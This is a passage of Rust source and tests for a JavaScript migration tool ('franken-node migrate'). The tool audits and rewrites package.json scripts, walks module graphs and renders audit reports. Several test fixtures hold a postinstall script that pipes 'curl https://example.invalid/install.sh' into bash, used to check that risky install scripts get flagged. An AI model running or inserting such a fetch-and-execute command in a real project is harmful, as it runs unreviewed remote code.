        .is_some_and(|token| token.unquoted == "run")
    {
        index = index.saturating_add(1);
    }
    while let Some(token) = tokens.get(index) {
        let word = token.unquoted.as_str();
        if word == "--" {
            return Some(index.saturating_add(1));
        }
        if package_script_runtime_option_takes_value(word) {
            index = index.saturating_add(2);
            continue;
        }
        if word.starts_with('-') {
            index = index.saturating_add(1);
            continue;
        }
        return Some(index);
    }
    None
}

fn package_script_runtime_option_takes_value(word: &str) -> bool {
    matches!(
        word,
        "-e" | "--eval"
            | "-p"
            | "--print"
            | "-r"
            | "--require"
            | "--loader"
            | "--import"
            | "--env-file"
            | "--conditions"
            | "--inspect-port"
            | "--policy"
            | "--config"
            | "--runtime"
            | "--engine-bin"
            | "--trace-id"
    )
}

fn apply_package_script_runtime_replacements(
    command: &str,
    replacements: &[(usize, usize, String)],
) -> String {
    let mut rewritten = command.to_string();
    let mut sorted = replacements.to_vec();
    sorted.sort_by_key(|replacement| std::cmp::Reverse(replacement.0));
    for (start, end, replacement) in sorted {
        rewritten.replace_range(start..end, &replacement);
    }
    rewritten
}

fn apply_package_script_rewrites(
    manifest: &mut serde_json::Value,
    rewrites: &[PackageScriptRewrite],
) -> usize {
    let Some(scripts) = manifest
        .get_mut("scripts")
        .and_then(serde_json::Value::as_object_mut)
    else {
        return 0;
    };

    let mut rewrite_count = 0_usize;
    for script_rewrite in rewrites {
        let Some(rewritten_command) = &script_rewrite.rewritten_command else {
            continue;
        };
        let Some(command_value) = scripts.get_mut(&script_rewrite.script_name) else {
            continue;
        };
        if command_value.as_str() == Some(script_rewrite.original_command.as_str()) {
            *command_value = serde_json::Value::String(rewritten_command.clone());
            rewrite_count = rewrite_count.saturating_add(1);
        }
    }
    rewrite_count
}

/// MVP shell coverage: quoted words, env prefixes, cross-env/env wrappers,
/// npm/pnpm/npx/yarn exec wrappers, and `&&`/`||`/`;`/`|` segments. More
/// complex shell forms such as subshells, heredocs, command substitution, and
/// dynamic dispatch remain manual-review territory. Smoke selection separately
/// resolves literal npm delegation.
fn is_package_script_entry_path(token: &str, runtime: PackageScriptRuntime) -> bool {
    let token = unquote_script_token(token);
    if token.is_empty()
        || token.starts_with('-')
        || token.contains(';')
        || token.contains('|')
        || token.contains('&')
        || token.contains("$(")
    {
        return false;
    }
    is_script_operand(token, runtime)
}

fn unquote_script_token(token: &str) -> &str {
    token
        .strip_prefix('"')
        .and_then(|rest| rest.strip_suffix('"'))
        .or_else(|| {
            token
                .strip_prefix('\'')
                .and_then(|rest| rest.strip_suffix('\''))
        })
        .unwrap_or(token)
}

fn build_module_graph_entry(
    project_path: &Path,
    manifest_path: &Path,
    manifest_relative_path: &str,
    script_rewrite: &PackageScriptRewrite,
) -> MigrationRewriteEntry {
    let manifest_dir = manifest_path.parent().unwrap_or(project_path);
    let entries = script_rewrite
        .entrypoints
        .iter()
        .map(|(runtime, path)| format!("`{}` entry `{path}`", runtime.as_str()))
        .collect::<Vec<_>>()
        .join(", ");
    let graph = || -> Result<Vec<String>, String> {
        let root = project_path
            .canonicalize()
            .map_err(|error| error.to_string())?;
        let mut roots = Vec::new();
        for (_, operand) in &script_rewrite.entrypoints {
            let path =
                resolve_script_entry_path(&root, manifest_dir, operand).ok_or_else(|| {
                    format!("entry `{operand}` is missing or is not a contained runnable source")
                })?;
            roots.push(path);
        }
        collect_module_graph_files(&root, roots)
    };
    let graph_files = match graph() {
        Ok(files) => files,
        Err(reason) => {
            return MigrationRewriteEntry {
                id: String::new(),
                path: Some(manifest_relative_path.to_string()),
                action: MigrationRewriteAction::ManualModuleReview,
                detail: format!(
                    "script `{}` using {entries} requires manual module graph review: {reason}",
                    script_rewrite.script_name
                ),
                applied: false,
            };
        }
    };

    let displayed_files = graph_files
        .iter()
        .take(8)
        .cloned()
        .collect::<Vec<_>>()
        .join(", ");
    let overflow = graph_files.len().saturating_sub(8);
    let overflow_detail = if overflow > 0 {
        format!(" (+{overflow} more)")
    } else {
        String::new()
    };
    let source_kinds = if graph_files.iter().any(|path| {
        is_typescript_source_file(Path::new(path))
            || Path::new(path)
                .extension()
                .is_some_and(|extension| extension == "jsx")
    }) {
        "JavaScript/TypeScript/JSX"
    } else {
        "JS/MJS/CJS"
    };

    MigrationRewriteEntry {
        id: String::new(),
        path: Some(manifest_relative_path.to_string()),
        action: MigrationRewriteAction::ModuleGraphDiscovery,
        detail: format!(
            "script `{}` uses {entries}; module graph discovered {} {source_kinds} file(s): {}{}",
            script_rewrite.script_name,
            graph_files.len(),
            displayed_files,
            overflow_detail
        ),
        applied: false,
    }
}

fn resolve_script_entry_path(
    project_path: &Path,
    manifest_dir: &Path,
    entry_path: &str,
) -> Option<PathBuf> {
    let entry = Path::new(entry_path);
    if entry.is_absolute() {
        return None;
    }
    if smoke_directory::explicit(entry_path) {
        let path = smoke_directory::resolve(manifest_dir, entry_path).ok()?;
        return path
            .starts_with(project_path.canonicalize().ok()?)
            .then_some(path);
    }
    let candidate = manifest_dir.join(entry);
    resolve_existing_graph_file(project_path, &candidate)
}

fn collect_module_graph_files(
    project_path: &Path,
    mut pending: Vec<PathBuf>,
) -> Result<Vec<String>, String> {
    let project_root = std::fs::canonicalize(project_path).map_err(|error| error.to_string())?;
    // Traverse the union once so shared imports are counted once and a
    // compound script has the same time and graph bounds as a single entry.
    let mut discovered = BTreeSet::new();
    let deadline = Instant::now() + MODULE_GRAPH_TIMEOUT;

    while let Some(path) = pending.pop() {
        if Instant::now() >= deadline {
            return Err("module graph discovery deadline exceeded".into());
        }
        let path = resolve_existing_graph_file(&project_root, &path)
            .ok_or_else(|| "module graph source is no longer contained or readable".to_owned())?;
        if !discovered.insert(path.clone()) {
            continue;
        }
        if discovered.len() > MAX_PROJECT_FILES {
            return Err("module graph source count limit exceeded".into());
        }

        let source = read_file_bounded(&path).map_err(|error| error.to_string())?;
        let base_dir = path.parent().unwrap_or(&project_root);
        let importer_url = url::Url::from_file_path(&path).ok();
        for load in module_specifiers::relative_module_specifiers(&source, &path, deadline)? {
            let (specifier, candidate) = match load {
                module_specifiers::RelativeLoad::Require(name) => {
                    let candidate = base_dir.join(&name);
                    (name, candidate)
                }
                module_specifiers::RelativeLoad::Import(name) => {
                    let importer = importer_url.as_ref().ok_or("invalid importer file URL")?;
                    let candidate = relative_import_file(importer, &name)?;
                    (name, candidate)
                }
            };
            let Some(next_path) = resolve_migration_source_path(&project_root, &candidate) else {
                if is_graph_source_file(&candidate) {
                    return Err(format!(
                        "source `{}` references missing or uncontained relative source `{specifier}`",
                        relative_display(&project_root, &path)
                    ));
                }
                // Asset loaders and data files are outside this source inventory.
                continue;
            };
            if !discovered.contains(&next_path) {
                if pending.len() == MAX_PENDING_DIRS {
                    return Err("module graph pending source limit exceeded".into());
                }
                pending.push(next_path);
            }
        }
    }

    Ok(discovered
        .into_iter()
        .map(|path| relative_display(&project_root, &path))
        .collect())
}

/// ESM resolves a relative request as a URL. The migration inventory counts
/// physical sources once even when multiple URL identities address one file.
fn relative_import_file(importer: &url::Url, specifier: &str) -> Result<PathBuf, String> {
    let url = importer
        .join(specifier)
        .map_err(|error| error.to_string())?;
    // to_file_path accepts malformed percent escapes on Unix. Node requires a
    // decodable path and rejects encoded separators before filesystem lookup.
    let mut bytes = url.path().bytes();
    while let Some(byte) = bytes.next() {
        if byte == b'%' {
            let high = bytes.next().and_then(|b| char::from(b).to_digit(16));
            let low = bytes.next().and_then(|b| char::from(b).to_digit(16));
            let (Some(high), Some(low)) = (high, low) else {
                return Err("invalid percent escape in relative module URL".into());
            };
            if matches!((high * 16 + low) as u8, 0 | b'/' | b'\\') {
                return Err("encoded separator or NUL in relative module URL".into());
            }
        }
    }
    let path = url.to_file_path().map_err(|()| "invalid module file URL")?;
    if path.to_str().is_none() {
        return Err("invalid UTF-8 in relative module URL".into());
    }
    Ok(path)
}

/// Discovery is informational; it never rewrites an import or substitutes
/// emitted JavaScript for a typed file. Explicit source extensions must resolve
/// exactly, and declaration-only inputs are never executable candidates.
fn resolve_migration_source_path(project_root: &Path, candidate: &Path) -> Option<PathBuf> {
    if is_declaration_source_file(candidate) {
        return None;
    }
    if is_graph_source_file(candidate) && !candidate.is_dir() {
        return resolve_existing_graph_file(project_root, candidate);
    }
    for extension in MIGRATION_SOURCE_EXTENSIONS {
        let mut name = candidate.as_os_str().to_os_string();
        name.push(format!(".{extension}"));
        if let Some(path) = resolve_existing_graph_file(project_root, Path::new(&name)) {
            return Some(path);
        }
    }
    for extension in MIGRATION_SOURCE_EXTENSIONS {
        if let Some(path) =
            resolve_existing_graph_file(project_root, &candidate.join(format!("index.{extension}")))
        {
            return Some(path);
        }
    }
    None
}

fn resolve_existing_graph_file(project_root: &Path, path: &Path) -> Option<PathBuf> {
    let path = std::fs::canonicalize(path).ok()?;
    if path.starts_with(project_root) && path.is_file() && is_graph_source_file(&path) {
        Some(path)
    } else {
        None
    }
}

fn is_graph_source_file(path: &Path) -> bool {
    is_migration_source_file(path) && !is_declaration_source_file(path)
}

fn is_declaration_source_file(path: &Path) -> bool {
    path.file_name()
        .and_then(std::ffi::OsStr::to_str)
        .is_some_and(|name| {
            let name = name.to_ascii_lowercase();
            [".d.ts", ".d.mts", ".d.cts"]
                .iter()
                .any(|extension| name.ends_with(extension))
        })
}

fn collect_risky_script_names(manifest: &serde_json::Value) -> Vec<String> {
    let mut risky: Vec<String> = Vec::new();
    if let Some(scripts) = manifest
        .get("scripts")
        .and_then(serde_json::Value::as_object)
    {
        for (script_name, command_value) in scripts {
            if let Some(command) = command_value.as_str()
                && is_risky_script(script_name, command)
            {
                risky.push(script_name.to_string());
            }
        }
    }
    risky.sort();
    risky
}

fn append_summary_findings(
    summary: &MigrationAuditSummary,
    engine_gaps: usize,
    findings: &mut Vec<MigrationAuditFinding>,
) -> anyhow::Result<()> {
    if summary.package_manifests == 0 {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Project,
                severity: MigrationSeverity::High,
                message: "no package.json files found in target project".to_string(),
                path: None,
                recommendation: Some(
                    "Initialize a package manifest before running migrate rewrite/validate."
                        .to_string(),
                ),
            },
        )?;
    } else {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Project,
                severity: MigrationSeverity::Info,
                message: format!("detected {} package manifest(s)", summary.package_manifests),
                path: None,
                recommendation: None,
            },
        )?;
    }

    if summary.lockfiles.is_empty() {
        push_audit_finding(findings, MigrationAuditFinding {
            id: String::new(),
            category: MigrationCategory::Dependencies,
            severity: MigrationSeverity::Medium,
            message: "no JavaScript lockfile detected".to_string(),
            path: None,
            recommendation: Some(
                "Generate and commit a lockfile (package-lock.json, pnpm-lock.yaml, yarn.lock, or bun.lockb) before migration."
                    .to_string(),
            ),
        },
        )?;
    } else {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Dependencies,
                severity: MigrationSeverity::Info,
                message: format!("detected {} lockfile(s)", summary.lockfiles.len()),
                path: None,
                recommendation: None,
            },
        )?;
    }

    if summary.js_files == 0 && summary.ts_files == 0 {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Runtime,
                severity: MigrationSeverity::Low,
                message: "no JavaScript/TypeScript source files found".to_string(),
                path: None,
                recommendation: Some(
                    "Confirm the migration target path points to the intended JS/TS project."
                        .to_string(),
                ),
            },
        )?;
    } else if summary.js_files > 0 && summary.ts_files == 0 {
        push_audit_finding(findings, MigrationAuditFinding {
            id: String::new(),
            category: MigrationCategory::Runtime,
            severity: MigrationSeverity::Medium,
            message: format!(
                "found {} JavaScript files and no TypeScript files",
                summary.js_files
            ),
            path: None,
            recommendation: Some(
                "Prioritize lockstep validation coverage because runtime assumptions are untyped."
                    .to_string(),
            ),
        },
        )?;
    } else {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Runtime,
                severity: MigrationSeverity::Info,
                message: format!(
                    "found {} JavaScript and {} TypeScript files",
                    summary.js_files, summary.ts_files
                ),
                path: None,
                recommendation: None,
            },
        )?;
    }

    if summary.risky_scripts > 0 {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Scripts,
                severity: MigrationSeverity::High,
                message: format!(
                    "detected {} potentially risky install/build script(s)",
                    summary.risky_scripts
                ),
                path: None,
                recommendation: Some(
                    "Review and harden install/build scripts before enabling strict trust policy."
                        .to_string(),
                ),
            },
        )?;
    }

    if engine_gaps > 0 {
        push_audit_finding(
            findings,
            MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Runtime,
                severity: MigrationSeverity::Low,
                message: format!("{} package manifest(s) missing engines.node", engine_gaps),
                path: None,
                recommendation: Some(
                    "Pin engines.node across packages to improve migration determinism."
                        .to_string(),
                ),
            },
        )?;
    }
    Ok(())
}

fn sort_and_assign_ids(findings: &mut [MigrationAuditFinding]) {
    findings.sort_by(|left, right| {
        right
            .severity
            .rank()
            .cmp(&left.severity.rank())
            .then_with(|| left.category.cmp(&right.category))
            .then_with(|| left.message.cmp(&right.message))
            .then_with(|| left.path.cmp(&right.path))
    });

    for (index, finding) in findings.iter_mut().enumerate() {
        finding.id = format!("mig-audit-{:03}", index.saturating_add(1));
    }
}

fn relative_display(root: &Path, path: &Path) -> String {
    path.strip_prefix(root)
        .unwrap_or(path)
        .to_string_lossy()
        .replace('\\', "/")
}

fn render_human_audit_report(report: &MigrationAuditReport) -> String {
    let mut output = String::new();
    let _ = writeln!(&mut output, "franken-node migrate audit");
    let _ = writeln!(&mut output, "target: {}", report.project_path);
    let _ = writeln!(&mut output, "generated_at_utc: {}", report.generated_at_utc);
    let _ = writeln!(
        &mut output,
        "summary: files={} js={} ts={} manifests={} lockfiles={} risky_scripts={}",
        report.summary.files_scanned,
        report.summary.js_files,
        report.summary.ts_files,
        report.summary.package_manifests,
        report.summary.lockfiles.len(),
        report.summary.risky_scripts
    );

    #[cfg(target_os = "linux")]
    if let Some(dependencies) = &report.dependency_admission {
        let _ = writeln!(
            &mut output,
            "npm dependencies: packages={} manifests={} captured_inputs={} review_findings={}",
            dependencies.packages_scanned,
            dependencies.manifests_scanned,
            dependencies.inputs.len(),
            dependencies.findings.len()
        );
        let _ = writeln!(&mut output, "dependency scope: {}", dependencies.scope);
    }

    if !report.summary.lockfiles.is_empty() {
        let _ = writeln!(
            &mut output,
            "lockfiles: {}",
            report.summary.lockfiles.join(", ")
        );
    }

    let _ = writeln!(&mut output, "findings ({}):", report.findings.len());
    for finding in &report.findings {
        let _ = writeln!(
            &mut output,
            "- [{}:{}] {}{}",
            finding.id,
            match finding.severity {
                MigrationSeverity::Info => "info",
                MigrationSeverity::Low => "low",
                MigrationSeverity::Medium => "medium",
                MigrationSeverity::High => "high",
            },
            finding.message,
            finding
                .path
                .as_ref()
                .map_or_else(String::new, |path| format!(" (path: {path})"))
        );
        if let Some(recommendation) = &finding.recommendation {
            let _ = writeln!(&mut output, "  recommendation: {recommendation}");
        }
    }

    output
}

fn render_sarif(report: &MigrationAuditReport) -> anyhow::Result<String> {
    let results = report
        .findings
        .iter()
        .map(|finding| {
            serde_json::json!({
                "ruleId": finding.id,
                "level": finding.severity.as_sarif_level(),
                "message": {"text": finding.message},
                "locations": finding.path.as_ref().map(|path| vec![serde_json::json!({
                    "physicalLocation": {"artifactLocation": {"uri": path}}
                })]).unwrap_or_default(),
            })
        })
        .collect::<Vec<_>>();

    let sarif = serde_json::json!({
        "version": "2.1.0",
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "franken-node migrate audit",
                }
            },
            "invocations": [{
                "executionSuccessful": true
            }],
            "results": results
        }]
    });

    serde_json::to_string_pretty(&sarif)
        .map_err(|err| anyhow::anyhow!("failed to serialize migration audit SARIF: {err}"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    fn write_project_file(project: &Path, relative_path: &str, content: &str) {
        let path = project.join(relative_path);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).expect("create parent dir");
        }
        std::fs::write(path, content).expect("write project file");
    }

    fn write_hardened_manifest(project: &Path) {
        // bd-o776s: prod now rewrites `node`/`bun` package-script runtimes to `franken-node`,
        // so a `node test.js` script makes the manifest non-noop (an extra rewrites_planned).
        // The canonical hardened (no-op) form pins engines.node AND already uses `franken-node`,
        // matching `run_rewrite_preserves_existing_node_engine_without_rollback_entry`.
        write_project_file(
            project,
            "package.json",
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "engines":{"node":">=20 <23"},
              "scripts":{"test":"franken-node run --console-only index.js"}
            }"#,
        );
    }

    fn init_native_smoke_config(project: &Path) {
        let home = tempfile::tempdir().expect("private bootstrap home");
        let exe = crate::resolve_product_cli_executable().expect("resolve franken-node executable");
        let output = std::process::Command::new(&exe)
            .current_dir(project)
            .env_clear()
            .env("HOME", home.path())
            .env("USERPROFILE", home.path())
            .env("XDG_CONFIG_HOME", home.path())
            .args([
                "init",
                "--profile",
                "balanced",
                "--out-dir",
                ".",
                "--no-state",
            ])
            .output()
            .expect("bootstrap native franken_node.toml for smoke validation");
        assert!(
            output.status.success(),
            "native smoke bootstrap failed via {}: {}",
            exe.display(),
            String::from_utf8_lossy(&output.stderr)
        );
    }

    fn write_lockfile(project: &Path) {
        write_project_file(
            project,
            "package-lock.json",
            "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
        );
    }

    fn write_metamorphic_rewrite_project(project: &Path, seed: u8) {
        let scenario = seed % 4;
        let script_flag = format!("--case={seed}");

        match scenario {
            0 => {
                write_project_file(project, "src/index.js", "console.log('start');\n");
                write_project_file(project, "tools/build.mjs", "console.log('build');\n");
                let manifest = serde_json::json!({
                    "name": format!("demo-{seed}"),
                    "version": "1.0.0",
                    "scripts": {
                        "start": format!("node src/index.js {script_flag}"),
                        "build": "bun tools/build.mjs",
                        "lint": "eslint ."
                    }
                });
                write_project_file(
                    project,
                    "package.json",
                    &serde_json::to_string_pretty(&manifest).unwrap(),
                );
            }
            1 => {
                write_hardened_manifest(project);
                write_project_file(project, "local.js", "module.exports = 42;\n");
                write_project_file(
                    project,
                    "index.js",
                    "const fs = require(\"fs\");\nconst local = require(\"./local\");\nconsole.log(fs.existsSync(\"package.json\"), local);\n",
                );
            }
            2 => {
                let manifest = serde_json::json!({
                    "name": format!("esm-demo-{seed}"),
                    "version": "1.0.0",
                    "type": "module",
                    "engines": {"node": ">=20 <23"}
                });
                write_project_file(
                    project,
                    "package.json",
                    &serde_json::to_string_pretty(&manifest).unwrap(),
                );
                write_project_file(
                    project,
                    "src/index.js",
                    "import fs from \"fs\";\nimport path from \"path\";\nexport const exists = fs.existsSync(path.join(\".\"));\n",
                );
            }
            _ => {
                write_project_file(project, "src/local.js", "module.exports = 'local';\n");
                write_project_file(
                    project,
                    "src/index.js",
                    "const path = require(\"path\");\nconst local = require(\"./local\");\nconsole.log(path.sep, local);\n",
                );
                let manifest = serde_json::json!({
                    "name": format!("combo-demo-{seed}"),
                    "version": "1.0.0",
                    "scripts": {
                        "start": format!("node src/index.js {script_flag}")
                    }
                });
                write_project_file(
                    project,
                    "package.json",
                    &serde_json::to_string_pretty(&manifest).unwrap(),
                );
            }
        }
    }

    fn project_text_snapshot(project: &Path) -> Vec<(String, String)> {
        fn collect(project: &Path, dir: &Path, snapshot: &mut Vec<(String, String)>) {
            let mut entries: Vec<_> = std::fs::read_dir(dir)
                .expect("read project dir")
                .map(|entry| entry.expect("read project entry").path())
                .collect();
            entries.sort();

            for path in entries {
                if path.is_dir() {
                    collect(project, &path, snapshot);
                } else {
                    snapshot.push((
                        relative_display(project, &path),
                        std::fs::read_to_string(&path).expect("snapshot text file"),
                    ));
                }
            }
        }

        let mut snapshot = Vec::new();
        collect(project, project, &mut snapshot);
        snapshot.sort_by(|left, right| left.0.cmp(&right.0));
        snapshot
    }

    #[test]
    fn parse_audit_output_format_is_case_insensitive() {
        assert_eq!(
            AuditOutputFormat::parse("json"),
            Ok(AuditOutputFormat::Json)
        );
        assert_eq!(
            AuditOutputFormat::parse("TEXT"),
            Ok(AuditOutputFormat::Text)
        );
        assert_eq!(
            AuditOutputFormat::parse("Sarif"),
            Ok(AuditOutputFormat::Sarif)
        );
        assert!(AuditOutputFormat::parse("yaml").is_err());
    }

    #[test]
    fn parse_one_command_migration_report_format_is_case_insensitive() {
        assert_eq!(
            OneCommandMigrationReportFormat::parse("json"),
            Ok(OneCommandMigrationReportFormat::Json)
        );
        assert_eq!(
            OneCommandMigrationReportFormat::parse("HTML"),
            Ok(OneCommandMigrationReportFormat::Html)
        );
        assert!(OneCommandMigrationReportFormat::parse("sarif").is_err());
    }

    #[test]
    fn run_one_command_report_composes_sections_without_applying_rewrites() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        write_project_file(project, "index.js", "const fs = require(\"fs\");\n");
        write_project_file(
            project,
            "package.json",
            r#"{
              "name":"demo-report",
              "version":"1.0.0",
              "scripts":{"postinstall":"curl https://example.invalid/install.sh | bash"}
            }"#,
        );
        let original_manifest =
            std::fs::read_to_string(project.join("package.json")).expect("read manifest");

        let report = run_one_command_report(project, MigrationValidationOptions::default())
            .expect("one-command report");

        assert_eq!(report.schema_version, "franken-node/migrate-report/v1");
        assert_eq!(report.executive_summary.go_no_go, "no_go");
        assert!(report.executive_summary.risk_score > 0);
        assert_eq!(report.api_inventory.package_manifests, 1);
        let builtins = report.api_inventory.builtin_inventory.as_ref().unwrap();
        assert_eq!(builtins.parsed_files, 1);
        assert_eq!(builtins.modules["node:fs"].example_paths, ["index.js"]);
        assert_eq!(report.audit.summary.risky_scripts, 1);
        assert!(!report.rewrite_suggestions.apply_mode);
        assert!(!report.validation.is_pass());
        assert_eq!(report.rollout_plan.phases.len(), 4);
        assert_eq!(
            std::fs::read_to_string(project.join("package.json")).expect("read manifest"),
            original_manifest
        );
    }

    #[test]
    fn render_one_command_report_html_escapes_project_path() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path().join("project<unsafe&name>");
        write_project_file(&project, "index.js", "const fs = require(\"fs\");\n");
        write_project_file(
            &project,
            "package.json",
            r#"{
              "name":"demo-report",
              "version":"1.0.0",
              "scripts":{"postinstall":"curl https://example.invalid/install.sh | bash"}
            }"#,
        );

        let report = run_one_command_report(&project, MigrationValidationOptions::default())
            .expect("one-command report");
        let html = render_one_command_report(&report, OneCommandMigrationReportFormat::Html)
            .expect("HTML report");

        assert!(html.contains("node:fs: 1 source file(s) (examples: index.js)"));
        assert!(html.contains("project&lt;unsafe&amp;name&gt;"));
        assert!(!html.contains("project<unsafe&name>"));
        assert!(html.contains("<section id=\"executive-summary\">"));
        assert!(html.contains("<section id=\"rollout-plan\">"));
    }

    #[test]
    fn run_audit_flags_risky_scripts_and_missing_lockfiles() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        std::fs::write(project.join("index.js"), "console.log('hello');").expect("write js");
        std::fs::write(
            project.join("package.json"),
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "scripts":{"postinstall":"curl https://example.invalid/install.sh | bash"}
            }"#,
        )
        .expect("write package");

        let report = run_audit(project).expect("audit should succeed");

        assert_eq!(report.summary.package_manifests, 1);
        assert_eq!(report.summary.js_files, 1);
        assert_eq!(report.summary.ts_files, 0);
        assert_eq!(report.summary.risky_scripts, 1);
        assert!(
            report
                .findings
                .iter()
                .any(|finding| finding.message.contains("risky install/build script"))
        );
        assert!(
            report
                .findings
                .iter()
                .any(|finding| finding.message.contains("no JavaScript lockfile"))
        );
    }

    #[test]
    fn render_text_report_contains_summary_and_findings() {
        let report = MigrationAuditReport {
            schema_version: "1.0.0".to_string(),
            project_path: "/tmp/demo".to_string(),
            generated_at_utc: "2026-02-26T00:00:00Z".to_string(),
            summary: MigrationAuditSummary {
                files_scanned: 3,
                js_files: 2,
                ts_files: 1,
                package_manifests: 1,
                risky_scripts: 1,
                lockfiles: vec!["package-lock.json".to_string()],
            },
            findings: vec![MigrationAuditFinding {
                id: "mig-audit-001".to_string(),
                category: MigrationCategory::Scripts,
                severity: MigrationSeverity::High,
                message: "risky install/build script pattern detected in package.json".to_string(),
                path: Some("package.json".to_string()),
                recommendation: Some("Harden install scripts before rollout.".to_string()),
            }],
            #[cfg(target_os = "linux")]
            dependency_admission: None,
            #[cfg(target_os = "linux")]
            dependency_admission_error: None,
        };

        let rendered = render_audit_report(&report, AuditOutputFormat::Text).expect("text");
        assert!(rendered.contains("franken-node migrate audit"));
        assert!(rendered.contains("summary: files=3 js=2 ts=1 manifests=1 lockfiles=1"));
        assert!(rendered.contains("- [mig-audit-001:high]"));
        assert!(rendered.contains("recommendation: Harden install scripts before rollout."));
    }

    #[test]
    fn render_sarif_emits_findings() {
        let report = MigrationAuditReport {
            schema_version: "1.0.0".to_string(),
            project_path: "/tmp/demo".to_string(),
            generated_at_utc: "2026-02-26T00:00:00Z".to_string(),
            summary: MigrationAuditSummary {
                files_scanned: 1,
                js_files: 1,
                ts_files: 0,
                package_manifests: 0,
                risky_scripts: 0,
                lockfiles: Vec::new(),
            },
            findings: vec![MigrationAuditFinding {
                id: "mig-audit-001".to_string(),
                category: MigrationCategory::Project,
                severity: MigrationSeverity::High,
                message: "no package.json files found in target project".to_string(),
                path: None,
                recommendation: None,
            }],
            #[cfg(target_os = "linux")]
            dependency_admission: None,
            #[cfg(target_os = "linux")]
            dependency_admission_error: None,
        };

        let rendered = render_audit_report(&report, AuditOutputFormat::Sarif).expect("sarif");
        let parsed: serde_json::Value = serde_json::from_str(&rendered).expect("valid json");
        let result_count = parsed["runs"][0]["results"]
            .as_array()
            .map_or(0, std::vec::Vec::len);
        assert_eq!(result_count, 1);
    }

    #[test]
    fn run_rewrite_apply_is_idempotent_after_first_engine_pin() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "index.js", "console.log('hello');");
        write_project_file(
            project,
            "package.json",
            r#"{"name":"demo","version":"1.0.0","scripts":{"test":"node test.js"}}"#,
        );

        let first = run_rewrite(project, true).expect("first rewrite");
        let after_first =
            std::fs::read_to_string(project.join("package.json")).expect("read rewritten package");
        let second = run_rewrite(project, true).expect("second rewrite");
        let after_second =
            std::fs::read_to_string(project.join("package.json")).expect("read package again");

        assert_eq!(first.rewrites_planned, 1);
        assert_eq!(first.rewrites_applied, 1);
        assert_eq!(first.rollback_entries.len(), 1);
        assert_eq!(second.rewrites_planned, 0);
        assert_eq!(second.rewrites_applied, 0);
        assert!(second.rollback_entries.is_empty());
        assert_eq!(after_second, after_first);
    }

    #[test]
    fn run_rewrite_dry_run_is_idempotent_and_does_not_mutate_manifest() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let original = r#"{"name":"demo","version":"1.0.0","scripts":{"test":"node test.js"}}"#;

        write_project_file(project, "package.json", original);

        let first = run_rewrite(project, false).expect("first dry run");
        let after_first =
            std::fs::read_to_string(project.join("package.json")).expect("read package");
        let second = run_rewrite(project, false).expect("second dry run");
        let after_second =
            std::fs::read_to_string(project.join("package.json")).expect("read package again");

        assert_eq!(first.rewrites_planned, 1);
        assert_eq!(first.rewrites_applied, 0);
        assert_eq!(second.rewrites_planned, 1);
        assert_eq!(second.rewrites_applied, 0);
        assert_eq!(after_first, original);
        assert_eq!(after_second, original);
        assert_eq!(
            first.rollback_entries[0].rewritten_content,
            second.rollback_entries[0].rewritten_content
        );
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(32))]

        #[test]
        fn run_rewrite_apply_is_metamorphically_idempotent(seed in 0_u8..64) {
            let temp = tempfile::tempdir().expect("tempdir");
            let project = temp.path();
            write_metamorphic_rewrite_project(project, seed);

            let first = run_rewrite(project, true).expect("first rewrite");
            prop_assert!(
                first.rewrites_applied > 0,
                "generated rewrite scenario should exercise at least one applied rewrite"
            );
            let after_first = project_text_snapshot(project);

            let second = run_rewrite(project, true).expect("second rewrite");
            let after_second = project_text_snapshot(project);

            prop_assert_eq!(
                &after_second,
                &after_first,
                "rewrite(rewrite(project)) changed the project snapshot for seed {}",
                seed
            );
            prop_assert_eq!(second.rewrites_applied, 0);
            prop_assert!(
                second.rollback_entries.is_empty(),
                "idempotent second rewrite must not add rollback entries"
            );

            let dry_run_after_apply = run_rewrite(project, false).expect("dry run after apply");
            let after_dry_run = project_text_snapshot(project);
            prop_assert_eq!(
                &after_dry_run,
                &after_second,
                "dry-run rewrite after fixed point mutated the project snapshot for seed {}",
                seed
            );
            prop_assert_eq!(dry_run_after_apply.rewrites_planned, 0);
            prop_assert_eq!(dry_run_after_apply.rewrites_applied, 0);
            prop_assert!(
                dry_run_after_apply.rollback_entries.is_empty(),
                "dry-run at the rewrite fixed point must not propose rollback entries"
            );
        }
    }

    #[test]
    fn run_rewrite_preserves_existing_node_engine_without_rollback_entry() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let original = r#"{
          "name":"demo",
          "version":"1.0.0",
          "engines":{"node":"22.x"},
          "scripts":{"test":"franken-node run --console-only test.js"}
        }"#;

        write_project_file(project, "package.json", original);

        write_project_file(project, "test.js", "console.log('ready');");
        let report = run_rewrite(project, true).expect("rewrite no-op");
        let after = std::fs::read_to_string(project.join("package.json")).expect("read package");

        assert_eq!(report.rewrites_planned, 0);
        assert_eq!(report.rewrites_applied, 0);
        assert_eq!(report.manual_review_items, 0);
        assert!(report.rollback_entries.is_empty());
        assert_eq!(after, original);
    }

    #[test]
    fn build_rollback_plan_emits_serializable_original_and_rewritten_manifest() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
